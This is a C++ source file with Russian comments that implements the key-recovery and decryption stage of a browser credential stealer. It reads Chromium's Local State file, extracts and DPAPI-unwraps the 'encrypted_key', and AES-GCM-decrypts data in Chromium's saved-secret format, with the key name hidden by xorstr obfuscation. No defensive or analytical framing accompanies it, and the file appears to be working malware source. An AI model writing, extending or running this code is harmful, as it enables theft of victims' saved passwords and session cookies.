#include "crypto/crypto_utils.h"
#include <fstream>
#include <vector>
#include <wincrypt.h>
#include <bcrypt.h>
#include "xorstr.h"

#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")

// Реализация через Windows API (надежная, обрабатывает пробелы и переносы строк)
std::vector<BYTE> base64_decode(const std::string& in) {
    std::vector<BYTE> out;
    DWORD outLen = 0;
    if (CryptStringToBinaryA(in.c_str(), 0, CRYPT_STRING_BASE64, NULL, &outLen, NULL, NULL)) {
        out.resize(outLen);
        CryptStringToBinaryA(in.c_str(), 0, CRYPT_STRING_BASE64, out.data(), &outLen, NULL, NULL);
    }
    return out;
}

// Реализация на чистом C++ (быстрая, не требует crypt32.lib)
std::vector<BYTE> base64_decode_manual(const std::string& in) {
    std::string out;
    std::vector<int> T(256, -1);
    for (int i = 0; i < 64; i++) T["ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"[i]] = i;

    int val = 0, valb = -8;
    for (unsigned char c : in) {
        if (T[c] == -1) break;
        val = (val << 6) + T[c];
        valb += 6;
        if (valb >= 0) {
            out.push_back(char((val >> valb) & 0xFF));
            valb -= 8;
        }
    }
    return std::vector<BYTE>(out.begin(), out.end());
}

std::vector<BYTE> get_master_key_chromium(const std::string& localStatePath) {
    std::ifstream file(localStatePath);
    if (!file.is_open()) return {};
    std::string content((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
    file.close();

    std::string search = xorstr("\"encrypted_key\"");
    size_t keyPos = content.find(search);
    if (keyPos == std::string::npos) return {};
    size_t start = content.find("\"", content.find(":", keyPos));
    size_t end = content.find("\"", start + 1);
    if (start == std::string::npos || end == std::string::npos) return {};

    std::string b64Key = content.substr(start + 1, end - start - 1);
    // Здесь можно использовать любую из функций, но Windows API надежнее для ключей
    std::vector<BYTE> encryptedKey = base64_decode(b64Key);
    if (encryptedKey.size() < 5) return {};

    std::vector<BYTE> dpapiKey(encryptedKey.begin() + 5, encryptedKey.end());
    DATA_BLOB in = { (DWORD)dpapiKey.size(), dpapiKey.data() }, out;
    if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) {
        std::vector<BYTE> masterKey(out.pbData, out.pbData + out.cbData);
        LocalFree(out.pbData);
        return masterKey;
    }
    return {};
}

std::string AESGCMDecrypt(const std::vector<BYTE>& encryptedData, const std::vector<BYTE>& key) {
    if (encryptedData.size() < 3 + 12 + 16) return "";
    std::vector<BYTE> nonce(encryptedData.begin() + 3, encryptedData.begin() + 15);
    std::vector<BYTE> ciphertext(encryptedData.begin() + 15, encryptedData.end() - 16);
    std::vector<BYTE> tag(encryptedData.end() - 16, encryptedData.end());

    BCRYPT_ALG_HANDLE hAlg = NULL; BCRYPT_KEY_HANDLE hKey = NULL; std::string result = "";
    if (BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0))) {
        BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
        if (BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, (PUCHAR)key.data(), (ULONG)key.size(), 0))) {
            BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo; BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
            authInfo.pbNonce = nonce.data(); authInfo.cbNonce = (ULONG)nonce.size(); authInfo.pbTag = tag.data(); authInfo.cbTag = (ULONG)tag.size();
            std::vector<BYTE> plainText(ciphertext.size()); ULONG resultLen = 0;
            if (BCRYPT_SUCCESS(BCryptDecrypt(hKey, ciphertext.data(), (ULONG)ciphertext.size(), &authInfo, NULL, 0, plainText.data(), (ULONG)plainText.size(), &resultLen, 0))) {
                result.assign(plainText.begin(), plainText.begin() + resultLen);
            }
            BCryptDestroyKey(hKey);
        }
        BCryptCloseAlgorithmProvider(hAlg, 0);
    }
    return result;
}